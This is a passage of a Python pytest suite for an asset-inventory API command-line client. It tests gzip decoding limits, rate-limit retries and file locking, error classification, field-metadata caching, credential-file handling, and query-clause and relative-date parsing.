    check("a multi-member body decodes whole", m.call("GET", "/CMDB/v2/x"), json.loads(page))

    # Truncated or corrupt: an error naming the cause, never a partial page parsed as a short result.
    for label, body, word in (("truncated", gzip.compress(page.encode())[:-12], "truncated"),
                              # compression method 7: only 8 (deflate) exists
                              ("corrupt", b"\x1f\x8b\x07\x00\x00\x00\x00\x00\x00\x03abc", "corrupt")):
        serve(body, "gzip")
        try:
            m.call("GET", "/CMDB/v2/x", retries=0)
            check("%s gzip raises" % label, False, True)
        except RuntimeError as e:
            check("%s gzip names the cause" % label, word in str(e), True)

    # The expansion ceiling: a small body that inflates past the limit is refused, and exactly at
    # the limit is fine -- so the bound is the limit, not one byte under it.
    bomb = gzip.compress(b"\0" * 4096)
    check("the bomb is small on the wire", len(bomb) < 200, True)
    check("exactly at the limit decodes", len(m._gunzip(bomb, limit=4096)), 4096)
    try:
        m._gunzip(bomb, limit=4095)
        check("past the limit raises", False, True)
    except ValueError as e:
        check("past the limit is refused by name", "expands past 4095" in str(e), True)
    # Across members too: the ceiling is on the whole body, not each member.
    try:
        m._gunzip(bomb + bomb, limit=6000)
        check("two members past the limit raise", False, True)
    except ValueError:
        check("the limit spans members", True, True)
    check("the shipped ceiling is far above any measured page (115MB)",
          m.GZIP_MAX_BYTES >= 1 << 30, True)


def test_transport_rate_limited(m, monkeypatch, capsys):
    """HTTP 429 is a throttle, not a fault: it is retried after Retry-After even when the caller
    passed retries=0, a bounded number of times, with a note on stderr so the wait isn't a silent
    hang. Past that it fails with the usual "HTTP <code>" string."""
    monkeypatch.setattr(m, "load_config", lambda: ("stack.example", "tok", None))
    monkeypatch.setattr(m, "pace", lambda: None)
    monkeypatch.setattr(m, "_ssl_context", lambda: None)
    slept = []
    monkeypatch.setattr(m.time, "sleep", lambda s: slept.append(s))

    def script(*replies):
        it = iter(replies)
        calls = []

        def rt(*a):
            calls.append(a[4])
            return next(it)
        monkeypatch.setattr(m, "_round_trip", rt)
        return calls

    calls = script((429, "slow down", None, "3"), (200, '{"ok": true}', None, None))
    check("a 429 is retried even with retries=0", m.call("GET", "/CMDB/v2/x", retries=0), {"ok": True})
    check("...after the wait the server asked for", slept, [3.0])
    check("...exactly once", len(calls), 2)
    err = capsys.readouterr().err
    check("...and says so on stderr", "HTTP 429" in err and "3s" in err, True)

    # A throttle doesn't spend the caller's retries: 429 then a 500 then success, with retries=1.
    slept.clear()
    calls = script((429, "", None, "1"), (500, "boom", None, None), (200, '{"ok": 1}', None, None))
    check("a throttle leaves the caller's retry intact", m.call("GET", "/CMDB/v2/x", retries=1), {"ok": 1})
    check("...so all three round trips happen", len(calls), 3)

    # Bounded: a stack that keeps answering 429 fails after RATE_LIMITED_RETRIES extra tries.
    slept.clear()
    calls = script(*[(429, "still busy", None, "2")] * 10)
    try:
        m.call("GET", "/CMDB/v2/x", retries=0)
        check("a persistent 429 raises", False, True)
    except RuntimeError as e:
        check("a persistent 429 keeps the HTTP <code> shape", str(e).startswith("HTTP 429:"), True)
        check("...which classifies as an http_error", m.classify_connect_error(str(e)), ("http_error", 429))
    check("...after the bounded number of tries", len(calls), 1 + m.RATE_LIMITED_RETRIES)
    capsys.readouterr()

    # Retry-After parsing: delta-seconds, HTTP-date, absent, garbage -- always within [1, MAX].
    now = datetime.datetime.now(datetime.timezone.utc)
    future = (now + datetime.timedelta(seconds=30)).strftime("%a, %d %b %Y %H:%M:%S GMT")
    past = (now - datetime.timedelta(hours=1)).strftime("%a, %d %b %Y %H:%M:%S GMT")
    ra = m._retry_after_seconds
    check("delta-seconds is used as given", ra("7", 1), 7.0)
    check("a long ask is clamped to the one-minute window", ra("3600", 1), m.RETRY_AFTER_MAX)
    check("zero still waits a second", ra("0", 1), 1.0)
    check("an HTTP-date in the future waits until then", 25 <= ra(future, 1) <= 30, True)
    check("an HTTP-date in the past waits the minimum", ra(past, 1), 1.0)
    check("absent backs off 5s", ra(None, 1), 5.0)
    check("...then 10s", ra(None, 2), 10.0)
    check("garbage falls back like absent", ra("soon-ish", 1), 5.0)
    check("a negative number is not delta-seconds", ra("-5", 1), 5.0)


def test_pace(m, monkeypatch, tmp_path):
    """The 60/min budget is enforced across PROCESSES, not just threads. Two concurrent callers
    used to read the same stamps and each append only its own -- the second write clobbered the
    first, double-spending the hard budget -- and a reader catching a half-written file hit the
    ValueError fallback and reset the stamps entirely."""
    import threading
    tmp = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "RL_PATH", os.path.join(tmp, ".ratelimit"))
    # Mutual exclusion with SEPARATE lock objects on the same path -- what two processes hold.
    counter = os.path.join(tmp, "counter")
    with open(counter, "w") as f:
        f.write("0")

    def bump(n):
        for _ in range(n):
            with m._FileLock(m.RL_PATH + ".lock"):
                with open(counter) as f:
                    v = int(f.read())
                with open(counter, "w") as f:
                    f.write(str(v + 1))

    ts = [threading.Thread(target=bump, args=(25,)) for _ in range(4)]
    for t in ts:
        t.start()
    for t in ts:
        t.join()
    with open(counter) as f:
        check("separate lock handles exclude each other", f.read(), "100")

    # pace() end to end: every call leaves exactly one live stamp, no resets, no clobbers.
    for _ in range(5):
        m.pace()
    with open(m.RL_PATH) as f:
        stamps = [s for s in f.read().split() if s.strip()]
    check("every paced call left its stamp", len(stamps), 5)

    # A clock that ran ahead and was corrected (NTP step, resumed VM, dual boot) leaves stamps
    # the sliding window can never expire. The retry loop then computed a wait, slept, and found
    # the same stamps -- forever, with nothing printed. Every verb simply hung.
    future = int(time.time() * 1000) + 3600 * 1000
    with open(m.RL_PATH, "w") as f:
        f.write("\n".join(str(future + i) for i in range(m.RL_LIMIT + 5)))
    t0 = time.time()
    m.pace()
    check("a future-dated budget doesn't hang the CLI", time.time() - t0 < 2.0, True)
    with open(m.RL_PATH) as f:
        left = [int(x) for x in f.read().split() if x.strip()]
    check("...the future stamps are dropped, not counted", len(left), 1)
    check("...and the slot taken is now, not the future", left[0] <= int(time.time() * 1000), True)

    # The lock must degrade rather than spin when it can't be taken. Bounded by LOCK_MAX_WAIT.
    monkeypatch.setattr(m, "LOCK_MAX_WAIT", 0.05)
    outer = m._FileLock(m.RL_PATH + ".lock")
    with outer:
        t0 = time.time()
        with m._FileLock(m.RL_PATH + ".lock") as inner:
            pass
        check("an untakeable lock gives up instead of spinning", time.time() - t0 < 3.0, True)
        # Both platforms: a blocking POSIX flock had no ceiling at all (one wedged process
        # hangs every verb), and nesting two locks on one path deadlocked the thread outright
        # -- which is how CI caught this, since only Windows was non-blocking before.
        check("...and reports it didn't hold the lock", inner.held, False)


def test_check_classification(m, monkeypatch, capsys):
    """`check` classifies a probe's failure from the status line via classify_connect_error. The
    old substring scan over the WHOLE error string turned a 500 whose JSON body carried an error
    sub-code like "code":403001 into FORBIDDEN -- blaming the token for a server fault."""
    errors = {
        "/system/metrics/data": RuntimeError('HTTP 500: {"code":403001,"message":"boom"}'),
        "/metadata/asset": RuntimeError("HTTP 403: Forbidden"),
        "/data/cmdb": RuntimeError("HTTP 401: {}"),
        "/connector": RuntimeError("<urlopen error [Errno 11001] getaddrinfo failed>"),
    }

    def fake_call(method, endpoint, body=None, retries=1):
        for frag, e in errors.items():
            if frag in endpoint:
                raise e
        raise AssertionError("unexpected probe: %s" % endpoint)

    monkeypatch.setattr(m, "call", fake_call)
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    m.cmd_check(type("A", (), {})())
    buf = capsys.readouterr().out
    out = json.loads(buf)
    st = {c["area"]: c["status"] for c in out["capabilities"]}
    check("a 500 with a 403-ish body is HTTP_ERROR, not FORBIDDEN", st["System metrics"], "HTTP_ERROR")
    check("a real 403 is FORBIDDEN", st["Field metadata"], "FORBIDDEN")
    check("a 401 is UNAUTHORIZED", st["Data query"], "UNAUTHORIZED")
    check("no HTTP status at all is UNREACHABLE", st["Connectors"], "UNREACHABLE")
    check("...and the HTTP code is carried when known",
          [c.get("httpStatus") for c in out["capabilities"]], [500, 403, 401, None])


def test_field_metadata(m, monkeypatch, tmp_path):
    """Field metadata is what tells a typo apart from a real zero, and a List field apart from a
    String one. It used to be populated only by an explicit `refresh-fields`, defaulting every field
    to "String" when absent -- which made `summary --by` query a multi-valued field with `==`."""
    import contextlib, io
    META = {"metadata": [{"fieldName": "Risk_Score", "dataType": "Float"},
                         {"fieldName": "sourcetype", "dataType": "List"},
                         {"fieldName": "Count_KEV", "dataType": "Integer"},
                         {"fieldName": "Risk_Level", "dataType": "String"}]}
    tmp = tempfile.mkdtemp(dir=tmp_path)
    fetches = []

    def fake_call(method, endpoint, body=None, retries=1):
        if "/metadata/" in endpoint:
            fetches.append(endpoint)
            return META
        raise AssertionError("unexpected call to %s" % endpoint)

    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "call", fake_call)
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    monkeypatch.setattr(m, "_FIELD_MAP", dict(m._FIELD_MAP))
    m._FIELD_MAP.clear()
    # No cache on disk: types must come from a fetch, not from a "String" default.
    check("cold cache still types a List field", m.field_type("asset", "sourcetype"), "List")
    check("...and a Float field", m.field_type("asset", "Risk_Score"), "Float")
    check("...and an Integer field", m.field_type("asset", "Count_KEV"), "Integer")
    check("metadata fetched exactly once", len(fetches), 1)
    check("...and written to the cache",
          any(f.startswith("fields.") for f in os.listdir(tmp)), True)
    m._FIELD_MAP.clear()
    check("second process reads the cache, no refetch",
          (m.field_type("asset", "sourcetype"), len(fetches)), ("List", 1))

    # A cold fill under a fan-out happens once. build_digest runs summarize_by and top_n
    # concurrently; unlocked, both missed the memo and both fetched the same ~1MB metadata,
    # each burning a slot of the 60/min budget on exactly the clean-install path.
    import time as _time
    m._FIELD_MAP.clear()
    monkeypatch.setattr(m, "CFG_DIR", tempfile.mkdtemp(dir=tmp_path))
    fetches.clear()

    def slow_call(method, endpoint, body=None, retries=1):
        _time.sleep(0.05)   # widen the race window the lock must close
        return fake_call(method, endpoint, body, retries)

    monkeypatch.setattr(m, "call", slow_call)
    rs = m.parallel([(lambda: m.field_type("asset", "sourcetype")) for _ in range(4)])
    check("concurrent cold loads fetch metadata once", (set(rs), len(fetches)), ({"List"}, 1))
    monkeypatch.setattr(m, "call", fake_call)

    # Name validation: a typo must raise, not sail through into a query returning 0.
    def err(fn, *a):
        try:
            fn(*a)
            return None
        except SystemExit:
            return "exited"

    buf = io.StringIO()
    with contextlib.redirect_stderr(buf):
        check("unknown field is rejected", err(m.check_fields, "asset", "Rsk_Score"), "exited")
    check("...naming the closest match", "Risk_Score" in buf.getvalue(), True)
    buf = io.StringIO()
    with contextlib.redirect_stderr(buf):
        check("case-only miss is rejected", err(m.check_fields, "asset", "risk_score"), "exited")
    check("...and says case-sensitive", "case-sensitive" in buf.getvalue(), True)
    check("a valid field passes", m.check_fields("asset", "Risk_Score", "sourcetype"), None)

    # Metadata unreachable (scoped token): degrade, never invent a validation failure.
    m._FIELD_MAP.clear()
    monkeypatch.setattr(m, "CFG_DIR", os.path.join(tmp, "empty"))

    def deny(method, endpoint, body=None, retries=1):
        raise RuntimeError("HTTP 403: Forbidden")

    monkeypatch.setattr(m, "call", deny)
    check("no metadata -> no false rejection", m.check_fields("asset", "Whatever"), None)
    check("no metadata -> type falls back to String", m.field_type("asset", "Whatever"), "String")


def test_top_ladder(m, monkeypatch, tmp_path):
    """`top` on an unbounded field (epoch timestamps, byte counts) used to die with a TypeError:
    every ladder rung filled -- including the top one -- so nothing bracketed the threshold from
    above and the refinement computed float(None). The fix climbs x10 until a probe under-fills,
    and past even that it answers with the best filling threshold instead of crashing."""
    tmp = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    META = {"metadata": [{"fieldName": "Last_Seen", "dataType": "Float"},
                         {"fieldName": "Ingest_Bytes", "dataType": "Float"}]}

    def make_call(count_at):
        def fake_call(method, endpoint, body=None, retries=1):
            if "/metadata/" in endpoint:
                return META
            clause = body["query"][0][0]
            paging = body.get("paging", {})
            if paging.get("recordsPerPage") == 1:
                return {"totalRecords": count_at(clause["value"])}
            page = paging.get("page", 0)
            return {"data": [{"Asset_Name": "A%d" % (page * 100 + i), clause["searchFieldName"]: 1.6e9,
                              "Risk_Level": "1-low", "IP_Address": "10.0.0.1", "OS": "linux"}
                             for i in range(100)]}
        return fake_call

    monkeypatch.setattr(m, "_FIELD_MAP", dict(m._FIELD_MAP))
    m._FIELD_MAP.clear()
    # 600 records all valued ~1.6e9: every ladder rung fills, so no rung brackets from above.
    monkeypatch.setattr(m, "call", make_call(lambda t: 600 if t <= 1.6e9 else 0))
    out = m.top_n("asset", "Last_Seen", 10)
    check("unbounded field returns a ranking instead of crashing", len(out["top"]), 10)
    check("...with a climbed, bracketed threshold", out["matchedAtThreshold"] >= 1e9, True)
    check("...and the exact tail count", out["totalInTail"], 600)
    check("...untruncated", out.get("truncated"), None)

    # Values outrunning even the x10 climb: refinement is skipped, the verb still answers.
    monkeypatch.setattr(m, "call", make_call(lambda t: 600))
    out = m.top_n("asset", "Ingest_Bytes", 10)
    check("a field beyond the climb's reach still answers", len(out["top"]), 10)
    check("...with the full tail intact", out["totalInTail"], 600)

    # --- a warm cache can tighten (2026-09-25 performance review) -------------------------------
    # The measured shape, with made-up counts: the cached 1000 rung matched about three times what
    # 3000 did, on a stack with huge records. A warm hit used to stop at its first probe forever.
    probes = []

    def counting(count_at):
        inner = make_call(count_at)

        def f(method, endpoint, body=None, retries=1):
            if body and (body.get("paging") or {}).get("recordsPerPage") == 1:
                probes.append(body["query"][0][0]["value"])
            return inner(method, endpoint, body, retries)
        return f
    check("the ladder has the half-decade rungs", (3000 in m.TOP_LADDER, 30000 in m.TOP_LADDER), (True, True))
    m._top_rung_save("asset", "Last_Seen", 1000)
    monkeypatch.setattr(m, "call", counting(lambda t: 90 if t <= 1000 else 25 if t <= 3000 else 0))
    out = m.top_n("asset", "Last_Seen", 10)
    check("a loose warm hit climbs to the tighter rung", (out["matchedAtThreshold"], out["totalInTail"]), (3000.0, 25))
    check("...in two extra probes, stopping at the first that under-fills", probes, [1000.0, 3000.0, 10000.0])
    check("...and remembers it", m.TOP_LADDER[m._top_rung_start("asset", "Last_Seen")], 3000)
    check("...still returning the full top N", len(out["top"]), 10)
    probes.clear()
    m._top_rung_save("asset", "Last_Seen", 1000)
    monkeypatch.setattr(m, "call", counting(lambda t: 12 if t <= 1000 else 0))
    out = m.top_n("asset", "Last_Seen", 10)
    check("a tight warm hit stays one probe", probes, [1000.0])
    check("...at the cached rung", out["matchedAtThreshold"], 1000.0)

    # --- count_records: no record downloaded, and a fallback if the trick ever stops working --
    sent = []

    def fake(resp):
        def f(method, endpoint, body=None, retries=1):
            sent.append(body["paging"])
            r = resp(body["paging"]["page"])
            if isinstance(r, Exception):
                raise r
            return r
        return f
    monkeypatch.setattr(m, "call", fake(lambda page: {"totalRecords": 42, "data": []}))
    check("a count asks for the page past the end", (m.count_records("asset", []), sent),
          (42, [{"page": m.COUNT_PAGE, "recordsPerPage": 1}]))
    sent.clear()
    monkeypatch.setattr(m, "call",
                        fake(lambda page: {"data": []} if page else {"totalRecords": 7, "data": [{}]}))
    check("no totalRecords there falls back to page 0", (m.count_records("asset", []), len(sent)), (7, 2))
    sent.clear()
    monkeypatch.setattr(m, "call",
                        fake(lambda page: RuntimeError("HTTP 400: page out of range") if page else {"totalRecords": 5}))
    check("...so does a 400", m.count_records("asset", []), 5)
    monkeypatch.setattr(m, "call", fake(lambda page: RuntimeError("HTTP 500: boom")))
    try:
        m.count_records("asset", [])
        raised = False
    except RuntimeError:
        raised = True
    check("a server error is not swallowed into a fallback", raised, True)


def test_stacks_registry(m, monkeypatch, capsys, tmp_path):
    """`stacks add` on an existing name is the token-rotation path, and it used to replace the
    registry entry wholesale -- dropping entity_salt, whose loss is unrecoverable: the next entity
    snapshot regenerates one and every earlier record reads as appeared-and-disappeared."""
    import io
    tmp = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "CFG_PATH", os.path.join(tmp, "config.json"))
    monkeypatch.setattr(m, "STACKS_PATH", os.path.join(tmp, "stacks.json"))

    def run(args):
        m.cmd_stacks_add(args)
        buf = capsys.readouterr().out
        return json.loads(buf)

    class A:
        name, fqdn, token, action_token = "demo", "demo.example.com", "tok-original", None

    out = run(A())
    check("first stack activates", out["activatedNow"], True)
    # Simulate what accumulates on a working install: the salt an entity snapshot minted,
    # plus a saved action token.
    reg = m.load_stacks()
    reg["stacks"]["demo"]["entity_salt"] = "abc123"
    reg["stacks"]["demo"]["action_token"] = "act-1"
    m.save_stacks(reg)
    m.mirror_active_to_config(reg)

    class B:
        name, fqdn, token, action_token = "demo", "demo.example.com", "tok-rotated", None

    out = run(B())
    reg = m.load_stacks()
    check("token rotation lands", reg["stacks"]["demo"]["api_token"], "tok-rotated")
    check("...preserving entity_salt", reg["stacks"]["demo"].get("entity_salt"), "abc123")
    check("...and the saved action token", reg["stacks"]["demo"].get("action_token"), "act-1")
    with open(m.CFG_PATH, encoding="utf-8-sig") as f:
        cfg = json.load(f)
    check("updating the active stack refreshes config.json", cfg.get("api_token"), "tok-rotated")
    check("...carrying the salt through the mirror", cfg.get("entity_salt"), "abc123")
    check("...and the note says so", "config.json refreshed" in out["note"], True)

    # Token files are written atomically (a truncated stacks.json loses EVERY stack's
    # credentials) and owner-only on POSIX (the default umask made them world-readable).
    check("no temp file survives a registry write",
          [f for f in os.listdir(tmp) if f.endswith(".tmp")], [])
    if os.name == "posix":
        import stat
        for fname in ("stacks.json", "config.json"):
            mode = stat.S_IMODE(os.stat(os.path.join(tmp, fname)).st_mode)
            check("%s is owner-only (0600)" % fname, oct(mode), oct(0o600))

    # Token channels that stay out of shell history and process listings.
    class C:
        name, fqdn, token, action_token = "demo", "demo.example.com", "-", None
    monkeypatch.setattr(sys, "stdin", io.StringIO("tok-stdin\n"))
    run(C())
    check("--token - reads from stdin", m.load_stacks()["stacks"]["demo"]["api_token"], "tok-stdin")

    class D:
        name, fqdn, token, action_token = "demo", "demo.example.com", None, None
    monkeypatch.setenv("MERIDIAN_API_TOKEN", "tok-env")
    run(D())
    check("omitted --token falls back to the env var",
          m.load_stacks()["stacks"]["demo"]["api_token"], "tok-env")

    # TLS posture is per stack and survives the mirror; it used to evaporate on any switch.
    class E:
        name, fqdn, token, action_token, insecure_tls = "lab", "lab.example.com", "tok-lab", None, True
    run(E())
    reg = m.load_stacks()
    check("--insecure-tls is stored on the stack", reg["stacks"]["lab"].get("insecure_tls"), True)
    reg["active"] = "lab"
    m.save_stacks(reg); m.mirror_active_to_config(reg)
    with open(m.CFG_PATH, encoding="utf-8-sig") as f:
        check("...and carried into config.json by the mirror", json.load(f).get("insecure_tls"), True)
    reg["active"] = "demo"
    m.save_stacks(reg); m.mirror_active_to_config(reg)
    with open(m.CFG_PATH, encoding="utf-8-sig") as f:
        check("...but never onto a verified stack", "insecure_tls" in json.load(f), False)

    # An upgraded install (config.json, no stacks.json) migrates salt and TLS posture into the
    # registry -- the migration must carry everything the mirror carries, or the first
    # `stacks add` strips them and the salt loss is unrecoverable.
    tmp2 = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp2)
    monkeypatch.setattr(m, "CFG_PATH", os.path.join(tmp2, "config.json"))
    monkeypatch.setattr(m, "STACKS_PATH", os.path.join(tmp2, "stacks.json"))
    m._private_write(m.CFG_PATH, {"fqdn": "old.example.com", "api_token": "tok-old",
                                  "entity_salt": "salt-old", "insecure_tls": True})
    reg = m.load_stacks()
    entry = reg["stacks"][next(iter(reg["stacks"]))]
    check("migration carries entity_salt", entry.get("entity_salt"), "salt-old")
    check("...and the TLS posture", entry.get("insecure_tls"), True)

    # config.json is documented as hand-editable (call()'s own TLS error says to set
    # insecure_tls there), but the mirror rewrote it from scratch -- so rotating a token with
    # `stacks add`, which now re-mirrors, silently dropped a hand-set posture and the next call
    # failed cert verification with no clue why.
    tmp3 = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp3)
    monkeypatch.setattr(m, "CFG_PATH", os.path.join(tmp3, "config.json"))
    monkeypatch.setattr(m, "STACKS_PATH", os.path.join(tmp3, "stacks.json"))

    class F:
        name, fqdn, token, action_token = "prod", "prod.example.com", "tok-1", None
    run(F())
    m._private_write(m.CFG_PATH, {"fqdn": "prod.example.com", "api_token": "tok-1",
                                  "insecure_tls": True, "custom_key": "kept"})

    class G:
        name, fqdn, token, action_token = "prod", "prod.example.com", "tok-2", None
    run(G())
    with open(m.CFG_PATH, encoding="utf-8-sig") as f:
        cfg = json.load(f)
    check("a token rotation keeps a hand-set insecure_tls", cfg.get("insecure_tls"), True)
    check("...and any other hand-added key", cfg.get("custom_key"), "kept")
    check("...while the new token lands", cfg.get("api_token"), "tok-2")
    check("...and the posture is promoted into the registry",
          m.load_stacks()["stacks"]["prod"].get("insecure_tls"), True)

    # ...but a switch to a DIFFERENT stack must not inherit the previous one's settings.
    class H:
        name, fqdn, token, action_token = "other", "other.example.com", "tok-3", None
    run(H())
    reg = m.load_stacks(); reg["active"] = "other"
    m.save_stacks(reg); m.mirror_active_to_config(reg)
    with open(m.CFG_PATH, encoding="utf-8-sig") as f:
        cfg = json.load(f)
    check("switching stacks does NOT inherit the other's TLS opt-out", "insecure_tls" in cfg, False)
    check("...nor its unrelated keys", "custom_key" in cfg, False)

    # Concurrent writers must not collide on one temp path (a scheduled snapshot's entity_salt
    # rewrite racing an interactive stacks switch produced invalid JSON, read as "not configured").
    import threading as _th
    errs = []
    def writer(tag):
        try:
            for _ in range(15):
                m._private_write(m.CFG_PATH, {"fqdn": "x.example", "api_token": tag, "pad": tag * 40})
        except Exception as e:
            errs.append(e)
    ts = [_th.Thread(target=writer, args=("a",)), _th.Thread(target=writer, args=("b",))]
    for t in ts: t.start()
    for t in ts: t.join()
    with open(m.CFG_PATH, encoding="utf-8-sig") as f:
        survived = json.load(f)        # must parse: never a half-written blend of both writers
    check("concurrent credential writes never corrupt the file", survived.get("api_token") in ("a", "b"), True)
    check("...and leave no temp files behind", [f for f in os.listdir(tmp3) if f.endswith(".tmp")], [])
    check("...with no write errors", errs, [])


def test_clause_parsing(m):
    """`--where` shape is checked locally. Omitting the type used to put the value in the type slot,
    which the API rejected with `Invalid operator: >=` -- blaming the operator, which was fine -- after
    spending a round trip to say so."""
    import contextlib, io

    def fails(clause):
        buf = io.StringIO()
        try:
            with contextlib.redirect_stderr(buf):
                m.parse_clause(clause)
            return None
        except SystemExit:
            return buf.getvalue()

    check("well-formed clause parses", m.parse_clause("Risk_Score >= Float 500"),
          {"searchFieldName": "Risk_Score", "operator": ">=", "type": "Float", "value": 500.0})
    check("Integer clause coerces to int", m.parse_clause("Count_KEV >= Integer 1")["value"], 1)
    check("valueless operator is fine", m.parse_clause("Owner_Name exists String")["value"], None)
    out = fails("Risk_Score >= 500")
    check("missing type is caught locally", bool(out), True)
    check("...and explains the value landed in the type slot", "type slot" in (out or ""), True)
    check("...and shows the corrected form", 'Risk_Score >= Float 500' in (out or ""), True)
    check("too-few tokens is caught", bool(fails("Risk_Score")), True)
    check("bogus type is caught", bool(fails("Risk_Score >= Flot 500")), True)
    check("non-numeric numeric value is caught", bool(fails("Risk_Score >= Float high")), True)
    check("clause_fields extracts names for validation",
          m.clause_fields(["Risk_Score >= Float 500", "OS match String Windows"]),
          ["Risk_Score", "OS"])

    # Multi-word operators. The parser used to do a fixed `split(None, 3)`, so every operator that
    # occupies more than one word pushed the type out of its slot and was rejected as a bad type. That
    # took out the DSL's ONLY negation (`not match` / `not in` -- there is no NOT wrapper), the four
    # windowed Datetime operators, and the three List `length` ones. Consequences, in order of how
    # quietly they failed: `metrics add --where` could never save a time-windowed count, so nothing in
    # the trend layer could track "new this week"; SKILL.md's own sample prompt about certificates
    # expiring in 30 days had no expressible form; and references/recipes.md documented a clause that
    # errored. Each arity is checked here so a future maxsplit "simplification" fails loudly.
    check("two-word negation parses", m.parse_clause("OS not match String Windows"),
          {"searchFieldName": "OS", "operator": "not match", "type": "String", "value": "Windows"})
    check("...and `not in`", m.parse_clause("sourcetype not in List aws")["operator"], "not in")
    check("List length operator parses",
          m.parse_clause("IP_Address length gt Integer 2")["operator"], "length gt")
    check("...and still coerces its numeric value",
          m.parse_clause("IP_Address length gt Integer 2")["value"], 2)
    # The operator table -- not the token position -- decides where the type slot starts, so a value
    # that happens to contain operator words cannot hijack the parse.
    check("a value containing operator words is not mistaken for one",
          m.parse_clause("sourcetype in List not match"),
          {"searchFieldName": "sourcetype", "operator": "in", "type": "List", "value": "not match"})
    check("a multi-word String value survives intact",
          m.parse_clause("OS match String Windows Server 2012")["value"], "Windows Server 2012")

    # The windowed Datetime operators are parsed and then REFUSED. Measured against a live stack, the
    # `past` spellings return HTTP 400 and the rest return HTTP 200 having ignored the window: the same
    # 52 records for 1, 30, 90 and 3650 days, where the true 90-day count via an absolute range is 51.
    # A number that is plausible, slightly wrong, and answers a question nobody asked is the exact
    # failure this suite exists to catch -- and as a saved metric it would record it weekly forever.
    for op in ("within past", "not within past", "within", "not within",
               "within future", "not within future"):
        out = fails("Expired_Datetime %s Datetime 90, days" % op)
        check("windowed operator %r is refused, not sent" % op, bool(out), True)
        check("...naming the working alternative", "Datetime" in (out or "") and "90d" in (out or ""),
              True)
    out = fails("Expired_Datetime within future Datetime 90, days")
    check("...and saying why, not just no", "ignoring the window" in (out or ""), True)
    # No surrounding quotes in these needles: `die` JSON-encodes the message, so the example's own
    # double quotes arrive backslash-escaped.
    check("...pointing a future window at an upper bound",
          "Expired_Datetime <= Datetime +90d" in out, True)
    check("...and a past window at a lower bound",
          "First_Discovered_Datetime >= Datetime -90d" in
          (fails("First_Discovered_Datetime within past Datetime 7, days") or ""), True)
    # A negation inverts the comparison, not the sign: "not within a trailing 90 days" means OLDER than
    # that, so `< -90d`. Suggesting `>= -90d` would hand back the complement of the intended set -- and
    # this is the case that matters most, since `not within Datetime 30, days` reported 0 stale assets
    # where `< -30d` reports 60.
    for op, want in (("not within past", "< Datetime -90d"), ("not within", "< Datetime -90d"),
                     ("within future", "<= Datetime +90d"), ("not within future", "> Datetime +90d"),
                     ("within past", ">= Datetime -90d"), ("within", ">= Datetime -90d")):
        check("%r is redirected to %r" % (op, want),
              want in (fails("Last_Discovered_Datetime %s Datetime 90, days" % op) or ""), True)

    # Relative Datetime values, resolved client-side. This is the supported route to a time window now
    # that the windowed operators are refused, so SKILL.md's advertised "certificates expiring in the
    # next 30 days" has an expressible form. Verified live: `>= -0d` + `<= +90d` returns 51, matching a
    # hand-built absolute range exactly, against the windowed operator's 52-for-any-window.
    now = datetime.datetime(2026, 8, 17, 14, 30, 0)
    check("a future relative date resolves to an end-of-day bound",
          m.resolve_relative_date("+90d", "<=", now), ("2026-11-15 23:59:59", None))
    check("a past relative date resolves to a start-of-day bound",
          m.resolve_relative_date("-30d", ">=", now), ("2026-07-18 00:00:00", None))
    check("weeks resolve too", m.resolve_relative_date("+2w", "<=", now)[0], "2026-08-31 23:59:59")
    check("`today` is accepted as a spelling of the current day",
          m.resolve_relative_date("today", ">=", now)[0], "2026-08-17 00:00:00")
    # A bare date lands at an unspecified point inside the day -- measured, `>= 2026-08-17` matched 51
    # records where `>= 2026-08-17 00:00:00` matched 52. The explicit time is what makes it exact.
    check("...always with an explicit time component",
          all(len(m.resolve_relative_date(v, o, now)[0]) == len("2026-08-17 00:00:00")
              for v, o in (("+1d", "<="), ("-1d", ">="), ("today", "<"))), True)
    check("an absolute value passes through untouched",
          m.resolve_relative_date("2026-01-01 00:00:00", ">="), (None, None))
    check("a non-date value passes through untouched",
          m.resolve_relative_date("Windows", "match"), (None, None))
    check("a relative date is refused on an equality operator",
          m.resolve_relative_date("+90d", "==")[0], None)
    check("...explaining that a whole day has no meaning there",
          "whole-day window" in (m.resolve_relative_date("+90d", "==")[1] or ""), True)
    check("a full clause resolves its relative value",
          m.parse_clause("Expired_Datetime <= Datetime +0d")["value"].endswith("23:59:59"), True)
    check("...and keeps the operator and type intact",
          [m.parse_clause("Expired_Datetime <= Datetime +0d")[k] for k in ("operator", "type")],
          ["<=", "Datetime"])
    check("a relative value on a non-Datetime type is left alone",
          m.parse_clause("Owner_Name match String +90d")["value"], "+90d")
    check("an equality operator with a relative date fails the clause",
          bool(fails("Expired_Datetime == Datetime +90d")), True)

    # An unknown operator is now its own message. The old parser reported whatever landed in the type
    # slot instead, which for a misspelled operator pointed at the wrong token entirely.
    out = fails("Risk_Score >>> Float 500")
    check("an unknown operator is caught", bool(out), True)
    check("...naming the operator, not the type slot", "'>>>' is not an operator" in (out or ""), True)
    check("...offering no operator it would then refuse",
          any(w in (out or "").split("Expected one of:")[-1].split(". For")[0] for w in ("within",)), False)
    # The example is `not match`, a multi-word operator that works: the list used to offer
    # `not within past` too, which is always refused, so a caller following it hit a second error.
    check("...and listing the multi-word ones it could have meant",
          "not match" in (out or ""), True)
    check("clause_fields still reads the field off a multi-word clause",
          m.clause_fields(["First_Time_Seen not within past Datetime 30, days"]), ["First_Time_Seen"])
    check("and_query nests a multi-word clause one-per-group",
          m.and_query(["OS not match String Windows", "Risk_Score >= Float 500"]),
          [[{"searchFieldName": "OS", "operator": "not match", "type": "String", "value": "Windows"}],
           [{"searchFieldName": "Risk_Score", "operator": ">=", "type": "Float", "value": 500.0}]])


def test_smartlabels(m, monkeypatch, tmp_path):
    """SmartLabels are the customer's own vocabulary, and Meridian ships an llmBusinessValue with each.
